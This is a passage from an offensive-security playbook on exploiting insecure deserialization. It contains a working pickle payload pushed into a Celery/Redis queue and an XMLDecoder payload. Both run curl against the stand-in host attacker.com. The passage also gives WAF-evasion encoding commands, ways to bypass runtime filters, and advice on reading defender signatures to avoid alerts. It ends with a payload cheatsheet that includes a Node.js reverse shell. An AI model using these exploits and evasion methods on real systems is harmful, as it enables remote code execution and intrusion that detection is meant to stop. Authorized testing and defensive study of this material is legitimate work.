# offensive-deserialization (continued - part 2)

```python
import redis, pickle, os

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://attacker.com/callback',))

r = redis.Redis(host='target-redis', port=6379)
r.lpush('celery', pickle.dumps({
    'body': pickle.dumps(Exploit()),
    'content-type': 'application/x-python-serialize',
}))
```

### Serverless Triggers

Serverless functions deserializing event payloads from S3, SNS, or SQS are
vulnerable when the event source is attacker-controllable (e.g., public upload).

```python
def handler(event, context):
    obj = s3.get_object(Bucket=event['Records'][0]['s3']['bucket']['name'],
                        Key=event['Records'][0]['s3']['object']['key'])
    data = pickle.loads(obj['Body'].read())  # RCE if attacker uploads to bucket
```

---
## Evasion Techniques

### WAF and Filter Bypass

```bash
# Double Base64 -- changes byte pattern
cat payload.bin | base64 | base64 > double_encoded.txt

# Gzip before Base64 -- entirely different pattern
gzip -c payload.bin | base64 > compressed_payload.txt

# URL encoding
cat payload.bin | python3 -c "import sys,urllib.parse; print(urllib.parse.quote(sys.stdin.buffer.read()))"

# Unicode escaping for JSON payloads -- replace ASCII in $type with \uXXXX
# Parameter splitting -- some apps concatenate params before deserializing
```

### Content-Type Manipulation

Switch the delivery format to bypass format-specific WAF rules:

```http
POST /api/endpoint HTTP/1.1
Content-Type: application/x-java-serialized-object

[binary payload]
```

```xml
<?xml version="1.0"?>
<java class="java.beans.XMLDecoder">
  <object class="java.lang.Runtime" method="getRuntime">
    <void method="exec">
      <string>curl http://attacker.com/callback</string>
    </void>
  </object>
</java>
```

### Encoding Layers

Many applications apply multiple encoding layers. Wrap your payload to match:

1. Serialize the gadget chain.
2. Encrypt with a known or leaked key (session cookies, ViewState machine keys).
3. Apply HMAC if integrity checks exist (requires the signing key).
4. Base64 encode, then URL encode if delivered via query parameter.

When you lack the key, look for default keys in framework documentation, key
disclosure via path traversal or SSRF, or padding oracle attacks to encrypt without
the key.

---
## Detection / Defender View

Understanding defensive detection helps you craft payloads that avoid alerts.

**Network signatures defenders match:**
- Java magic bytes `ac ed 00 05` / Base64 `rO0AB` in HTTP traffic
- .NET `AAEAAAD/////` in form fields or cookies
- PHP `O:\d+:"` in request parameters
- `$type` keys in JSON bodies (Json.NET)
- `_$$ND_FUNC$$_` in Node.js cookies
- `!!python/object` tags in YAML inputs

**Runtime defenses you will encounter:**
- Java `ObjectInputFilter` (JEP 290) -- class allowlists/denylists. Bypass with
  chains operating entirely within the allowed set.
- .NET `SerializationBinder` -- restricts type resolution. Bypass with types within
  the allowed namespace that still enable execution.
- PHP `allowed_classes` in `unserialize()` -- limits instantiation. Check for
  usable gadgets within the allowed classes. On PHP before 8.0, restrictions on
  a separate `unserialize()` call do not cover automatic PHAR metadata loading;
  PHP 8+ metadata calls have their own deserialization options.
- WAF rules on serialized patterns -- bypass with encoding, compression, or
  content-type switching.
- RASP -- instruments deserialization calls. Test with URLDNS or sleep payloads
  first to gauge coverage.

**Log artifacts your attack generates:**
- `ClassNotFoundException` / `ClassCastException` in server logs (failed chain)
- Stack traces referencing `ObjectInputStream`, `readObject`, `readResolve`
- Unusual outbound DNS/HTTP from the application server
- Process spawning from the JVM/interpreter process

---
## Engagement Cheatsheet

| Scenario | Tool | Payload | Verification |
|---|---|---|---|
| Java, Commons Collections 3.x | ysoserial | `CommonsCollections1`-`7` | URLDNS first |
| Java, unknown classpath | ysoserial | `URLDNS` then error-based enumeration | DNS callback |
| PHP Laravel 5.x-9.x | phpggc | `Laravel/RCE1`-`RCE10` | DNS or sleep |
| PHP before 8.0, file upload + file op | phpggc | `-p phar -pp header.jpg` polyglot | phar:// trigger |
| .NET BinaryFormatter | ysoserial.net | `TypeConfuseDelegate` | Process or DNS |
| .NET ViewState, known key | ysoserial.net | `-p ViewState` with key params | Blind exec |
| .NET Json.NET TypeNameHandling | ysoserial.net | `ObjectDataProvider` `-f Json.Net` | File write or OOB |
| Python pickle in web app | Manual | `__reduce__` + `os.system` | Curl callback |
| Python Celery/Redis | Manual | Pickle into task queue | All consumers exec |
| Python yaml.load | Manual | `!!python/object/apply:os.system` | OOB callback |
| Node.js node-serialize | Manual | `_$$ND_FUNC$$_function(){...}()` | Reverse shell |
| Ruby Marshal in Rails cookie | Manual | Gem::Requirement + secret_key_base | Session forge + RCE |
| K8s admission webhook | ysoserial/manual | Payload in pod annotation | Webhook callback |

**Safe confirmation sequence (always start here):**
1. Send URLDNS (Java) or DNS-callback command to confirm deserialization occurs.
2. Send sleep/delay payload to confirm code execution without network egress.
3. Escalate to engagement-authorized objective.

---
## Key References

**Tools:**
- ysoserial (Java): https://github.com/frohoff/ysoserial
- phpggc (PHP): https://github.com/ambionics/phpggc
- ysoserial.net (.NET): https://github.com/pwntester/ysoserial.net
- marshalsec (Java JNDI/RMI): https://github.com/mbechler/marshalsec
- GadgetInspector: https://github.com/JackOfMostTrades/gadgetinspector
- Burp Deserialization Scanner (BApp Store)

**Critical CVEs:**
CVE-2015-4852 (WebLogic T3), CVE-2017-7525 (Jackson defaultTyping),
CVE-2017-9805 (Struts 2 XStream), CVE-2018-1000861 (Jenkins Stapler),
CVE-2019-2725 (WebLogic XMLDecoder), CVE-2019-6340 (Drupal REST),
CVE-2019-18935 (Telerik UI .NET), CVE-2020-9484 (Tomcat session persistence),
CVE-2020-36188 (Jackson SSRF via JNDI), CVE-2021-21978 (VMware View Planner),
CVE-2023-34362 (MOVEit Transfer), CVE-2023-46604 (ActiveMQ RCE)

**Research:**
"Marshalling Pickles" (Frohoff/Lawrence, AppSecCali 2015), "Friday the 13th: JSON
Attacks" (Munoz/Mirosh, BlackHat 2017), "Are You My Type?" (Munoz/Mirosh, .NET
serializers), OWASP Deserialization Cheat Sheet, PortSwigger Insecure Deserialization.
